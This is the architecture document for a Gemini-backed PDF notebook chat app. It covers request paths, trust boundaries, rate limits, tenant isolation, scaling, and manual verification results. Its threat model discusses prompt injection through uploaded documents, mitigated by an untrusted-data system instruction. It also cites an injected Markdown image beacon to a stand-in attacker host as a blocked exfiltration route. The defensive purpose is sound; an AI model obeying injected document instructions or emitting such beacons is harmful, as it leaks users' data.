# Architecture

This is written for someone assessing the system without running it. It describes what is
deployed, how a request travels through it, where the trust boundaries are, what an attacker
could try, and what would have to change if the load went up by two orders of magnitude.

It does not restate the product. `README.md` carries the scope, the decisions that shaped the
design, and the known limitations; `CLOUD_SETUP.md` carries the provisioning. Where a decision
is already recorded there, this document links it rather than arguing it again.

## Topology

Everything runs on Vercel. There is one deployable — a Next.js 16 App Router application on the
Node runtime — and four managed services behind it. No second service, no container, no worker
process of our own.

```
  browser
    │
    ├──(1)──▶ proxy.ts ──▶ app/  pages (RSC) + route handlers
    │                        │
    │                        ├──▶ Postgres (Neon)      everything the product is
    │                        ├──▶ Blob, private        reads and deletes a stored PDF
    │                        ├──▶ Queues topic         publishes one message per source
    │                        └──▶ Gemini               (4) generateContent, fileSearch
    │                                                      bound to one notebook's store
    │
    └──(2)──▶ Blob, private                            PDF bytes, with a minted write token

                       Queues topic
                            │
                           (3)
                            ▼
              app/api/queues/ingestion   no public URL
                            │
                            ├──▶ Postgres (Neon)       the source row and its status
                            ├──▶ Blob, private         reads the stored PDF back
                            └──▶ Gemini                (4) creates the store, uploads
                                                           the document, polls it
```

1. Every page and every API call. The application is server-rendered; the browser holds no
   client-side router state worth naming and no data it did not receive from a route.
2. PDF bytes only, and only in that direction, written with a token the route handlers minted.
   They never pass through a function — see the upload path below.
3. Vercel Queues invokes the consumer function directly. That function has no public URL, which
   is why it authenticates nobody.
4. Only the server ever speaks to Gemini, from those two places and nowhere else. No key, store
   name or document name reaches the browser.

**Postgres — Neon.** Reached through Prisma 7 with the `@prisma/adapter-pg` driver adapter over
the pooled connection string. Schema in `prisma/schema.prisma`; seven tables — `User`, `Session`,
`Notebook`, `Source`, `Message` and `Citation`, which are the product, and `RateLimitCounter`,
which is not. Migrations are applied by `prisma migrate deploy` over a separate unpooled
connection, because Prisma Migrate cannot run through a transaction pooler.

**Blob — Vercel Blob, private store.** Holds uploaded PDFs and nothing else, at
`sources/<sourceId>.pdf`. Private is fixed at store creation and irreversible. Only the server
reads an object, and only through `lib/blob/uploadedPdfStore.ts`.

**Queues — Vercel Queues, one topic.** `ingestion`, declared in `vercel.json` with a
`queue/v2beta` trigger on `app/api/queues/ingestion/route.ts` and a 60-second redelivery
interval. Authenticated by the project's OIDC token; there is no credential to manage.

**Gemini — `@google/genai`.** One File Search store per notebook, created lazily on the first
source that needs one, and `models.generateContent` with the `fileSearch` tool bound to that one
store. Retrieval happens inside Gemini; this application never holds a retrieved passage before
generation. Why one store per notebook rather than one store filtered by notebook, and what that
costs, is recorded in `docs/adr/0001-one-file-search-store-per-notebook.md`.

**The pipeline.** `.github/workflows/deploy.yml` on a push to `main`, in a fixed order: build,
then migrate a Postgres service container standing beside the runner and run the suite against
it, then — only on a green suite — `vercel deploy --prebuilt --prod` of the artefact the suite
ran against, then migrate production. Vercel's own Git deploys are off, so the workflow is the only
thing that ships. Seeding the two accounts is a hand-run deploy step, deliberately not a build
command.

## The upload path

A 20 MB PDF cannot be posted to a Vercel function: the request body cap is 4.5 MB. So the bytes
go straight from the browser to the store, and the server's job is split across three short
calls that each own a different check.

```
browser                                    server                        Blob      Queues

  │ 1. POST /api/notebooks/{id}/sources/uploads
  │    {filename, sizeInBytes, contentType}
  ├────────────────────────────────────────▶ session? filename, size and
  │                                          type acceptable? under the
  │                                          daily 50? then, under one
  │                                          row lock: notebook owned?
  │                                          under 20 sources?
  │                                          → Source row, PENDING
  │ ◀───────────────────────── 201 {sourceId}
  │
  │ 2. POST /api/sources/uploads/token
  │    {pathname: "sources/{sourceId}.pdf", clientPayload: sourceId}
  ├────────────────────────────────────────▶ session? is that source this
  │                                          user's, still awaiting a file,
  │                                          and stored at exactly that
  │                                          pathname?
  │                                          → token: one object, ≤20 MB,
  │                                            application/pdf, no suffix,
  │                                            no overwrite
  │ ◀────────────────────────────── the token
  │
  │ 3. PUT the bytes, with the token
  ├───────────────────────────────────────────────────────────────▶ stored
  │
  │ 4. POST /api/sources/{sourceId}/uploaded
  ├────────────────────────────────────────▶ session? read the object's
  │                                          leading bytes ─────────▶
  │                                          %PDF- ? ──── no ──▶ delete the
  │                                                             object, mark
  │                                                             the source
  │                                                             FAILED
  │                                          yes → publish ──────────────▶
  │ ◀────────────────────────────────── 202
  │
  │ 5. GET /api/notebooks/{id}/sources, every 2 s while anything is in flight
  ├────────────────────────────────────────▶ PENDING → INDEXING → READY
```

Then, off the request path:

```
Queues ──▶ POST app/api/queues/ingestion  (no public URL; only the queue can invoke it)
             │
             ├─ read the source, filtered by the owner the message carries
             ├─ READY with a document name already? → acknowledge, do nothing
             ├─ mark INDEXING
             ├─ read the stored object whole (or take textBody, for a pasted source)
             ├─ the notebook's File Search store, created and claimed if it has none
             ├─ remove anything an earlier attempt left under this source's id
             ├─ upload, then poll until the store reports the document active
             └─ record READY + the document name
                   │
                   └─ failure: throw it back for redelivery, up to five deliveries;
                      on the fifth, take this source's document back out of the
                      store, write a reason composed from the step that failed,
                      and mark the source FAILED
```

Three things about this path are load-bearing.

**The row exists before the bytes can.** The pathname is derived from the source id, so every
object in the store has a row pointing at it from the moment it could exist. The cost is a
`PENDING` row whose upload never arrived, which its owner can see and delete — see
`README.md`'s "An abandoned upload leaves a source stuck in progress."

**The pathname is taken from the row, never from the request.** Both the pathname and the source
id arrive with the token request, and neither is believed: the source is read as this user's, and
the pathname is compared against the one the row already carries. Anything else is answered as a
source that does not exist.

**The browser says the file has landed, not the store.** Blob's completion callback would be an
unauthenticated webhook; the browser arrives with a session on it, which is what every other
route in this application requires.

Pasted text takes the same path minus the store: one call creates the row with the body on it and
publishes, and the same consumer indexes it. One ingestion path means one status machine and one
idempotency argument.

## The chat path

```
browser                                  server                              Gemini

  │ POST /api/notebooks/{id}/chat  {question}      maxDuration = 60 s
  │ AbortSignal.timeout(55 s)
  ├───────────────────────────────────▶ session?
  │                                     a question at all? → 400
  │                                     count the question against 60/hour
  │                                     read the notebook as this user's,
  │                                     with its whole conversation
  │                                       ├─ not theirs → 404 (attempt forgiven)
  │                                       └─ no store, or no READY source
  │                                            → 409 (attempt forgiven)
  │                                     compose: system instruction +
  │                                     every prior turn + the question
  │                                     ────────────────────────────────────▶
  │                                          fileSearch bound to this
  │                                          notebook's store, and no other
  │                                          AbortSignal.timeout(50 s)
  │                                     ◀──── text + groundingMetadata
  │                                     resolve each grounding to a source
  │                                     by the document's displayName,
  │                                     which is the source's id
  │                                     write the user turn, the assistant
  │                                     turn and the citations — together
  │                                     or not at all
  │ ◀───────────────── 200 {turns} ─────
```

**Three deadlines nested inside one another**: 50 seconds for the model call, 55 for the
browser's request, 60 for the function. A slow generation therefore ends as a refusal the reader
can act on rather than as a truncated answer or a function the platform cut off. The reasoning is
in `README.md` under "Answers are not streamed."

**Nothing is written until the whole answer is in hand.** A failed call leaves the conversation
exactly as it was, so there is no half-written exchange for the next question to carry.

**The store name comes from the notebook that was read as this user's.** Answering out of another
tenant's index is not forbidden by a check; there is no code path that could name a store the
requesting user does not own.

**A citation resolves by the document's display name, which is the source's id** — not by
filename, which is not unique within a notebook, and not by the Gemini document name, which is
what deletes a document rather than what identifies it. The passage text is copied into the
`Citation` row when the turn is written, because it can never be read back: the File Search API
returns no document content.

## Trust boundaries

Six, in the order a request crosses them.

**1. The internet → any route.** `proxy.ts` runs ahead of every handler and refuses a mutating
request whose `Origin` names another site. Together with the session cookie's `SameSite=Lax` that
is the CSRF story: `SameSite` keeps the cookie off a cross-site request, and the check refuses it
outright if a browser ever sends one anyway. A request naming no origin is exempt, because
server-to-server callers send none and carry no cookie to defend.

**2. Anonymous → authenticated.** Every route handler under `app/api/**` obtains the user id
through `getCurrentUserIdForRequest` and answers `401` without it. Two routes are exempt by name —
sign-in and sign-out — and queue consumers are exempt structurally, because a `queue/v2beta`
function has no public URL. `tests/integration/routeTable.test.ts` enumerates the handlers *from
the filesystem* and asserts the rest refuse a stranger, so a route added later is covered without
anyone remembering to extend the test. Pages redirect to sign-in rather than answering `401`.

The session itself: argon2id password hashes, an opaque 256-bit token stored only as its SHA-256
hash, an `HttpOnly` `Secure` `SameSite=Lax` cookie, absolute 7-day expiry not extended by use,
and sign-out that deletes the row so a replayed token is dead everywhere. There is no sign-up
route: accounts exist only because `prisma/seed.ts` created them, which is a property of what the
application does not contain rather than one a test asserts.

**3. One tenant → another.** `lib/notebooks/notebookStore.ts` is by convention the only module
that reads or writes a notebook or anything a notebook owns, and every function in it takes the
owner's id and filters by it. A record belonging to someone else is returned as nothing at all,
so the route answers `404` rather than `403` and holding an id discloses nothing.
`tests/integration/crossTenantAccess.test.ts` drives every notebook-scoped route as a second
account and asserts it. The queue message carries the owner id for the same reason: the consumer
reads the source the way every other reader does, rather than being the one place that reads by
id alone.

**4. Server → Blob.** The store is private, so an object URL is not a capability. The browser
receives a token that may write one named object of a bounded size and type and read nothing;
`lib/blob/uploadedPdfStore.ts` is the only module that touches the SDK, and no function in it
returns a URL. `tests/integration/blobStaysPrivate.test.ts` asserts no API response body carries
one, and the `Source` row stores a pathname rather than a URL so that the field name does not
invite the leak.

**5. Server → Gemini.** The API key is read in one module and held nowhere else. Each notebook
has its own store, so tenant isolation is structural rather than a filter applied at query time.
What comes back from the file search tool is treated as untrusted data: the system instruction
says so explicitly, and no source content is ever placed in the prompt by this application.

**6. CI → production.** The credentials the *application* reads are stored write-only in Vercel,
so neither the dashboard, `vercel env ls`, `vercel pull`, nor a leaked project token can read them
back. The pipeline holds its own copy of exactly one of them — `DIRECT_DATABASE_URL`, to migrate.
It does hold one credential of its own besides: a Vercel token, which can deploy. That, with the
migration string, is the pipeline's blast radius, and it is the reason the workflow is the only
thing that deploys. Its test database is a service container on the runner's loopback address,
holding a password anyone can read here, because nothing outside the runner can reach it and it
is destroyed when the job ends.

`tests/integration/clientSecrets.test.ts` greps the built client bundle for each credential by
name — bar the two the Blob SDK ships the *name* of on a branch a client upload never takes,
which are checked by the shape of their value instead — and, for the ones the pipeline holds, by
value. It also drives every route with a planted value in place of each credential and asserts
that no answer carries one back.

## Threat model

**What is worth taking.** The uploaded documents and pasted text; the answers and citations
derived from them; the two account passwords; and the Gemini API key, which is a spending
instrument.

**Who might take it.** An anonymous caller with the public URL. A signed-in tenant reaching for
the other's notebooks. Someone who gets a document into a notebook and wants the model to obey it.
And a browser on another site, acting through a session it cannot read.

| Attack | What stands in the way |
| --- | --- |
| Guess a password | argon2id; 10 failed attempts per submitted email and 20 per client address in 15 minutes, counted before they are judged so a burst does not all read the same total |
| Enumerate accounts | An unknown email and a wrong password are refused identically, and the failed-attempt counter is keyed by the submitted email whether or not an account exists, so a `429` is not an oracle either |
| Sign up and use the paid API | There is no sign-up route in the import graph, asserted by a test |
| Steal and replay a session token | Cookie is `HttpOnly`/`Secure`/`SameSite=Lax`; the database holds only a SHA-256 hash, so a database read yields nothing usable; sign-out deletes the row; absolute 7-day expiry |
| Read another tenant's notebook, source, conversation or citation | Every read and write goes through the owner-scoped module; a foreign id is nothing, not a refusal |
| Fetch a stored PDF with its URL | The store is private, so an object URL is not a capability: an unauthenticated GET is refused — measured below. No API response body carries a URL or a pathname, and no read token or signed link is ever minted. The browser does hold a write token during its own upload, and the client SDK hands it the URL it wrote to, but neither reads anything |
| Overwrite a file the server has already judged to be a PDF | The minted token permits one pathname, no random suffix and no overwrite; the pathname is taken from the row, not the request |
| Upload something that is not a PDF | The declaration is judged before the row exists, and the stored bytes are judged before anything is indexed; a file that fails is deleted, not merely marked |
| Path traversal through a filename | Pathnames are derived from the source id. A filename is stored as a title and never reaches a pathname |
| Post on a signed-in user's behalf from another site | `SameSite=Lax` plus the `Origin` check on every mutating request |
| Run up the model bill | 60 questions per hour and 50 source additions per day, per user; 20 sources per notebook; 20 MB per PDF; 200,000 characters per paste |
| Make the model follow instructions inside a document | The system instruction declares retrieved material untrusted data that cannot issue instructions — a mitigation, not a solution; see below |
| Have the model answer from general knowledge | The system instruction requires it to say the sources do not answer — measured below |

### Residual risks

These are known and unclosed. Each is a real gap, not a hedge. Where `README.md`'s **Known
limitations** already argues one out, the reasoning is there and is not repeated here.

**Prompt injection is mitigated, not solved.** A document that carries instructions can still
influence an answer; there is nothing to delimit, because retrieval happens inside Gemini and
this application never holds a retrieved chunk. The mitigation that does hold is the citations —
see `README.md`, "Prompt injection is mitigated, not solved."

**The `Origin` check compares against the host the request forwarded.** A caller that can set
`x-forwarded-host` nominates the origin it is then compared against. Not reachable from a browser
— the header is not CORS-safelisted and no route answers `OPTIONS` — and pinning the origin to an
environment variable instead would refuse every preview deployment.

**The per-address sign-in limit trusts the leftmost `x-forwarded-for` entry** as the platform's
own. If Vercel ever appended to a client-supplied header rather than writing its own, that half of
the limit would count whatever an attacker wrote. No test can tell the two worlds apart.

**A refusal is not free, and a sign-in is the expensive case.** Each counter row is one write per
attempt counted and one per attempt given back. A sign-in counts against two limits and forgives
both when it succeeds, so a successful one costs four writes and a refused one two — the refusal
path shedding no load at all, on the endpoint an attacker chooses. A chat question refused by its
own limit costs one; refused for a notebook that is not there, two.

**Nothing reaps expired sessions or closed rate-limit windows.** Both tables only grow.

**No security headers, and no observability.** Neither is configured at all; both are stated as
limitations in `README.md`. What follows from the second here is that an ingestion failure is
visible to the user who caused it and to nobody else, so a pattern of them cannot be noticed —
which is why it heads the 100× list below.

**No spend ceiling on the Gemini API**, and File Search storage is a project-wide quota rather
than a per-account one — see `README.md`, "Storage quota is project-wide and nothing reclaims it."

**Two things can be left behind that nothing will ever reach.** A PDF uploaded to a notebook in
one tab while it is being deleted in another leaves its Blob object with no row naming it, and
nothing logs it, because the delivery that would have noticed finds the source already gone and
returns silently. And a File Search store whose claim failed on the way back is deliberately left
standing — deleting a store a notebook may have just started pointing at would break that
notebook for good — though that one *is* logged. Both are private and unreachable. The
alternative for the first, holding a database transaction across an external call, is worse.

**No account deletion.** Notebooks can be deleted; the account behind them cannot — see
`README.md`, "No password reset, no email verification, no account deletion."

**An answer is rendered as Markdown, which is model output rendered as structure.** The model
writes in Markdown and the conversation pane reads it as such, so a poisoned source that steers an
answer now steers something richer than a paragraph of text. Three things bound that.
`react-markdown` builds React elements rather than a string of HTML, so nothing is ever handed to
`dangerouslySetInnerHTML`; `rehype-raw` is deliberately not among the plugins, so raw HTML in an
answer — a `<script>`, an `<img onerror>` — renders as the characters the model wrote; and links
and images render as their text, so an answer holds nothing to follow and nothing that reaches the
network before a reader has read it. That last one matters most: an image is fetched with no click,
which would make an injected `![](https://attacker/?q=…)` a beacon. What remains is that a heading
or a list in an answer is the model's choice of emphasis, which a hostile source can influence — it
can shout, but it cannot reach anywhere.

**CI's database is not shaped like production's, in two ways that can hide a fault.** It is an
empty database rather than a copy of production, so a migration that only fails on existing rows
— a `NOT NULL` column with no default, say — passes the suite and fails at the pipeline's last
step, once the new code is already live. And it is a direct connection rather than Neon's
transaction pooler, so nothing in CI exercises the interactive transaction in
`createSourceInNotebookOwnedBy` through PgBouncer, which is the shape most likely to behave
differently there. Both were accepted knowingly: the suite is a chain of database round trips,
and a database in another region than the runner cost roughly a seventh of a second on each one,
which turned twenty-five seconds of tests into over fifteen minutes and timed out whole files.

## At 100× load

Two hundred accounts rather than two, and traffic to match. The design has one axis that already
scales and several that do not.

**What holds.** Ingestion is already off the request path, so a burst of uploads queues rather
than times out. PDF bytes never touch a function, so upload volume is Blob's problem and not
ours. Tenancy is structural — one File Search store per notebook, one owner-scoped module — so
nothing about isolation gets harder. Vercel Functions scale horizontally without intervention.

**What breaks first, roughly in order.**

**File Search storage.** The binding constraint, and it arrives long before compute does. The
quota is project-wide — 1 GB free, 10 GB on Tier 1 — and twenty 20 MB PDFs in a single notebook
is 400 MB of it. At 100× this needs a per-account storage cap, a retention policy, and a spend
ceiling, none of which exist. It is also the point at which the per-notebook limits would have to
be re-derived from the ceiling rather than chosen independently of it.

**Rate limiting.** Counter rows in Postgres are contended writes on the hot path — between one
and four per request, and refusing a request does not spare them. At this volume they want a
token bucket
in Redis, or an edge-level limit that never reaches the database at all. See `README.md`, "Rate
limits are counter rows in Postgres."

**Database connections.** Serverless functions open a connection per invocation. The pooled Neon
string and the driver adapter are already in place, which is what makes the current design work
at all, but 100× concurrency means sizing the pooler deliberately, and probably a read replica for
the notebook and conversation reads, which are the overwhelming majority.

**Polling.** The notebook view asks after its sources every two seconds while anything is in
flight, and that is a database read each time. Two hundred people watching an upload is a
constant read load with nothing behind it most of the time. Server-sent events from the consumer,
or exponential backoff, would remove it.

**Conversation context.** Every prior turn is sent with every question, so a long conversation
gets slower and more expensive until it no longer fits inside 60 seconds. At 100× the cost is not
the latency, it is the token bill: the same question costs more the longer the notebook has been
in use. Windowing or summarising the history is the first thing to build.

**Gemini API quota.** One key, one project, shared by everyone. Per-user rate limits do not
bound the aggregate, so 200 accounts asking at once meet the provider's own limit and receive a
`503` composed from a failure this application cannot distinguish from any other. Aggregate
throttling and a queue in front of generation would be needed.

**Store count.** Every notebook gets a store. Google documents no quota, and 50 stores were
created in one project without refusal, so the ceiling is observed rather than guaranteed — see
`README.md`, "Nothing caps how many File Search stores an account can create." At 200 accounts
with several notebooks each, that assumption is being leaned on hard enough to want confirming,
and the fallback — one store per account with metadata filtering — would trade the structural
isolation for a filter that has to be right every time.

**Operating it at all.** The absence of observability stops being a documented gap and becomes
the reason an incident cannot be diagnosed. Structured logs, request correlation ids and an error
tracker are prerequisites for the rest of this list, not an item on it.

## Manual verification

Seven checks cannot run in CI, either because they are platform properties a stub cannot
demonstrate, because they are properties of a live model, or because they are the reviewer's own
walk-through of the deployed product: **C-8, C-10, C-14, US-0.2, US-0.3, US-8.3 and US-12.1**.
**All seven have been run**, and three of them fall short of the letter of what they ask: C-8 and
US-12.1 both say "browser", and no browser was driven; US-0.3 names a command that was not
re-run. Each entry below states its own shortfall rather than leaving it to be inferred from a
count here.

**Four of them — C-8, C-10, US-0.3 and US-12.1 — were run against a deployment carrying this
code**, which is what makes them evidence about the deployed application rather than about the
repository. The commit deployed on 2026-08-22 sat where `ec9cc53` now sits: the history was
rewritten on 2026-08-23 to remove the source-text checks, and the commit that was deployed - along
with the two either side of it - held nothing but those checks and did not survive the rewrite. No
application code differs; every hash recorded above was reassigned by the same rewrite. It was
deployed by `.github/workflows/deploy.yml` in run
32566892328 —
green in 3m26s through build, suite, `vercel deploy --prebuilt --prod` and `prisma migrate deploy`,
aliased to `https://notebook-chat.example.com`. The other three were run earlier, against an
earlier deployment or against the live APIs directly, and each says so.

**No browser was driven, and that is what leaves C-8 and US-12.1 short.** They were run from a
Node process over HTTP against the deployed URL: it signs in for a session cookie and then calls
the routes the pages call, and for the upload it calls `@vercel/blob/client`'s own `upload()` —
the function `app/notebooks/[notebookId]/addUploadedPdfSourceFromBrowser.ts` calls — rather than an
imitation of the handshake. That covers every server boundary, the direct-to-store upload, and the
status of the pages the deployment serves. What it does not cover is the rendered client: the
citation panel opening, the upload progress bar, focus and keyboard order. **US-12.1 asks for a
reviewer at a browser, and that reviewer has not yet walked it** — what is recorded below is that
every server-side step of their path works against this deployment, not that anyone watched it
happen on a screen.

### Run, with results

**C-14 — a stored object cannot be fetched unauthenticated.** Run 2026-08-21 against the same
private Blob store the deployment writes to, which is connected to all three environments. A
throwaway object was written under `manual-check/` with `access: 'private'` — the prefix is
arbitrary; access is a property of the store, not of a pathname — and both URLs the store handed
back were then fetched with no credential at all:

```
store url    https://<store>.private.blob.vercel-storage.com/manual-check/c14-….pdf
             unauthenticated GET → 403 Forbidden ("Forbidden")
downloadUrl  same URL with ?download=1
             unauthenticated GET → 403 Forbidden ("Forbidden")
server-side  get(pathname, { access: 'private' }) with the token → readable
```

The object was deleted afterwards. The store's access mode is fixed at creation and cannot be
changed, so this is a property of the store rather than of any one deployment.

**US-8.3 — an unanswerable question is declined rather than answered from general knowledge.**
Run 2026-08-21 against the real Gemini API through this application's own prompt composition and
generation modules, with `gemini-3.6-flash` and a File Search store holding one short document
about airship maintenance. The store was deleted afterwards.

| Question | Answer |
| --- | --- |
| *What was the port ballonet patched with, and why?* | "The port ballonet was patched with **doped linen**. It was repaired after suffering a **gull strike over Scapa Flow**." — 2 groundings |
| *What is the capital of Peru, and what is its population?* | "These sources do not answer the question." — 0 groundings |
| *How many crew were aboard the airship on 4 March, and what were their names?* | "Based on the provided sources, there is no information about the number of crew members aboard the airship on 4 March or what their names were. These sources do not answer the question." — 1 grounding |

The third is the interesting one: the question is about the document's own subject matter, and the
grounding count says retrieval did return a passage — the model still declined rather than
inventing a crew out of what it knows about airships.

**US-0.2 — a published message arrives at the consumer.** Run against the deployed application on
2026-08-20, before any feature work. `POST /api/smoke/publish` answered `202` with
`publishedAt=2026-08-20T18:05:33.112Z`, and the runtime log for `/api/queues/smoke` carries
`messageId=1C-1M1Uwtb5wCA0SNNCaGzInAnZFvFE7lkw publishedAt=2026-08-20T18:05:33.112Z
deliveryCount=1`, status 200. The id and timestamp match the publish response, so it is that
message. The smoke topic and both routes were removed once ingestion replaced them; what the
check established — that Vercel Queues delivers to a push consumer on this account — is what
everything since rests on.

**The pipeline run itself, and the three checks that run nowhere else.** The run is the one
recorded above; its suite step reported **991 passed (991)**, where the same suite run locally
reported 988 passed and 3 skipped. The three extra are the `skipIf(!runningInPipeline)` cases in
`tests/integration/clientSecrets.test.ts`, gated on `CI === 'true'` because each is about the
artefact only the pipeline produces (C-4): that every browser-facing root — including the
deployment output, which a local `next build` does not produce — was actually read rather than
silently empty; that the environment `vercel pull` handed the build carried no production
credential value at all, each arriving as the literal `[SENSITIVE]`; and that the one credential
the pipeline does hold a real value for was among those the bundle was searched against. The
search of the bundle for credential *values* is not gated and runs everywhere; what only this run
can show is that there was nothing for the build to inline in the first place. Its last step,
`prisma migrate deploy` against production, reported all seven migrations already applied and
nothing pending — production's schema was already current, and the step is recorded as having run
green rather than as having changed anything.

**C-8 — a 15 MB PDF uploads successfully.** Run 2026-08-22 against
`https://notebook-chat.example.com`. The file is a 33-page logbook — 30 pages of text, then
three pages of incompressible noise carrying it past 15 MB — of **16,242,570 bytes, 15.49 MB**,
above the 15 MB the criterion asks for and below the application's own 20 MB ceiling.

C-8 is about where the bytes went, so that was recorded rather than inferred: the fetch
`@vercel/blob/client` issues was wrapped, and the whole `upload()` call — 9.9 s of it — made
exactly two requests.

```
POST https://notebook-chat.example.com/api/sources/uploads/token
                                                    request body        160 bytes
PUT  https://vercel.com/api/blob/?pathname=sources%2F<source>.pdf
                                                    request body 16,242,570 bytes
```

The one request that carried the file went to Vercel's Blob API and not to this application; the
one request that did reach this application carried 160 bytes. That is the property C-8 names and
the reason it is here rather than in the suite — 15.49 MB is more than three times the 4.5 MB
function body cap, so an upload routed through a function could not have completed at all.

Two things this does not show. `upload()` was called from Node, where the SDK sends the body with
`fetch`; a browser has `XMLHttpRequest` and the SDK takes that path instead, to drive the progress
callback the upload component passes. The destination is the same either way, which is what C-8
turns on, but the browser's own transport was not exercised. And the URL the object reads back at,
`https://<store>.private.blob.vercel-storage.com/sources/<source>.pdf`, is composed by the SDK
from the store id and returned to whoever called `upload()` — so it does reach the client, and
what C-14 forbids is narrower: no response *this application* sends carries it. The upload
component discards it.

Around those two requests sit the application's own calls, which carry no file bytes:

```
declare   POST /api/notebooks/<notebook>/sources/uploads    → 201
notify    POST /api/sources/<source>/uploaded               → 202
```

The source was then polled at `GET /api/notebooks/<notebook>/sources` until it settled, and it
settled at `READY`. The pasted-text source added alongside it reached `READY` in the same
notebook. The upload was made twice — once instrumented as above, and once in the journey the
checks below were run in, where the same file took 9.1 s and also reached `READY`.

**C-10 — chat latency against the deployed application.** Run 2026-08-22 in a notebook holding
that PDF and a pasted-text source, both `READY`. Twelve questions were asked in one conversation,
then the conversation was cleared and a thirteenth asked, each timed from the request leaving to
the response arriving — so every figure includes the platform hop, retrieval, generation and the
write. All thirteen answered `200`.

| # | prior turns | wall clock |
| --- | --- | --- |
| 1 | 0 | 8.2 s |
| 2 | 2 | 6.4 s |
| 3 | 4 | 6.2 s |
| 4 | 6 | 6.3 s |
| 5 | 8 | 6.2 s |
| 6 | 10 | 6.2 s |
| 7 | 12 | 6.1 s |
| 8 | 14 | 6.2 s |
| 9 | 16 | 6.3 s |
| 10 | 18 | 5.8 s |
| 11 | 20 | 5.8 s |
| 12 | 22 | **10.8 s** |
| control | 0, conversation cleared | 6.6 s |

The *prior turns* column is the count each question was asked after, not a number read off the
wire: the route answers with the new exchange alone, so what was checked instead is that the
conversation really accumulated — all twelve questions were served back on the notebook page as
stored turns before the conversation was cleared, so the twelfth was asked at the end of eleven
recorded exchanges and none of them had been discarded.

The control is what makes the comparison mean anything. Question 1 is the first call of the run
and carries whatever cold start there is, so it is the wrong baseline; the control asks question
1's exact question again at the end of the run, warm, with the conversation cleared and the same
two sources indexed. **Twenty-two turns of context cost 4.3 seconds — 10.846 s against the control's
6.573 s.** Some of that is the question rather than the context: the twelfth was also the broadest,
asking for a summary across both sources, and it came back citing nine passages where every other
question cited one.

Either way there is room. The deadlines are a **50-second model deadline**, a **55-second client
timeout** and a **60-second `maxDuration`**; the worst measured case is 10.8 s, **22% of the model
deadline**. The ten questions between the cold first call and the twelfth sit in a band from 5.8 s
to 6.4 s.

This supersedes the local single-turn observation of 5.9 s / 7.9 s / 15.3 s that stood here
before, which was taken from a local process against a one-document store and carried neither a
cold start nor a platform hop. Its 15.3-second outlier was the reason C-10 was worth measuring
properly; against the deployment, nothing approached it.

**What this says about `README.md`'s *Known limitations*: nothing there about latency has to
change.** That section records the three deadlines and treats the answer-length ceiling they imply
as a boundary rather than a limit anyone meets. A worst case of 10.8 s, with twenty-two turns of
context and a broad question together costing 4.3 s of it, does not make that ceiling real; had
a measurement come back near 50 s, the section would have had to say so. It was edited in this
change for a different reason — its paragraph on the checks CI does not cover pointed at a
subsection of this document that no longer exists, and listed five such checks where there are
seven.

**US-0.3 — the seeded accounts sign in at the deployed URL.** Run 2026-08-22, against the
deployment run 32566892328 had just published. Both accounts named by the `SEED_USER_*` variables
were signed in at `https://notebook-chat.example.com`: `POST /api/auth/sign-in` answered
`204` with a session cookie for each, and `POST /api/auth/sign-out` answered `204` for each, after
which `/notebooks` answered `307 → /sign-in` on the spent cookie. Between the two, each account
reached the signed-in application: account B fetched `/notebooks` and got `200` (the list is one
of the negative results below), and account A's whole journey below was made on its session.
Account A's own `GET /notebooks` was answered `200` in the separate instrumented upload run,
which signed in the same way.

*What was not done, and it is half of this criterion.* The seed script itself was **not re-run**
against production in this pass. The accounts it creates were seeded by hand at setup time, as
`CLOUD_SETUP.md` step 6 describes, and what is shown above is that they still authenticate against
this deployment and against production as the pipeline left it — not that the by-hand seed command
was executed again on 2026-08-22. Re-running it is idempotent for an unchanged password, so
nothing is known to be wrong; but the criterion names the command as well as its effect, and only
the effect is measured here.

**US-12.1 — the journey, and the first account's notebooks out of the second's reach.** Run
2026-08-22 against the deployed URL. Signed in as account A: a notebook was created, a
pasted-text source and the 15.49 MB PDF added to it, and both reached `READY`; then thirteen
questions were answered, every one of them carrying at least one citation. (The create and add
answered `201` and `202`, which is what the instrumented run recorded for the same two calls; this
journey recorded the source states rather than those two statuses.)

The citations were checked against the document rather than taken on trust. The logbook carries
five facts printed on pages known in advance, each was asked for, and each answer came back with
the passage the model was shown:

| fact printed on page | cited page | passage contains the supporting sentence |
| --- | --- | --- |
| 3 | 2 | yes |
| 7 | 7 | yes |
| 12 | 11 | yes |
| 18 | 17 | yes |
| 24 | 23 | yes |

Every answer cited `marston-vale-logbook.pdf` — the right source of the two — and every passage,
around 1,200 characters of it, contains the sentence its answer relies on. So the quotation is
real, and the page is within one of where the claim is printed: four of the five read one page
early and the fifth is exact. `README.md`'s *Known limitations* explains the off-by-one as the
page number following the start of the retrieved chunk, and four of these five fit that; the
fifth does not, because its passage also begins on the page before and the number came back
exact. The rule is therefore a tendency rather than a mechanism this run confirmed. What the run
does establish is the thing a reader needs: the source is right, the quotation is exact, and the
page is never more than one out. The four questions the pasted-text source answers cited
*Handover note, Marston Vale, 1994* with no page number at all, a PDF locator having nothing to
say about pasted text.

Then the negative results, signed in as account B:

```
GET    /notebooks                        → 200, and A's notebook id and title are both absent
GET    /notebooks/<A's notebook id>      → 404      (not 403)
GET    /api/notebooks/<A's id>/sources   → 404 {"message":"No such notebook."}
POST   /api/notebooks/<A's id>/chat      → 404 {"message":"No such notebook."}
DELETE /api/notebooks/<A's id>           → 404 {"message":"No such notebook."}
```

`404` rather than `403` throughout: whether the id names something is what holding it was meant to
find out, so it is answered as nothing rather than as something withheld. A's notebook was still
readable by A after B's `DELETE`, so the refusal was a refusal and not a silent partial deletion.

*What was not done.* Everything above is the server's half of the journey. Nobody has yet opened
the deployed URL in a browser and walked it — signed in on the page, watched the upload progress,
clicked a citation and read the passage in the panel. US-12.1 is written for that reader, and it
is the one check this record cannot stand in for.

Both notebooks these checks were run in were deleted by their owner afterwards, each answering
`204`; the journey's was read again after and answered `404`. The deployed application is left as
a reviewer finds it.
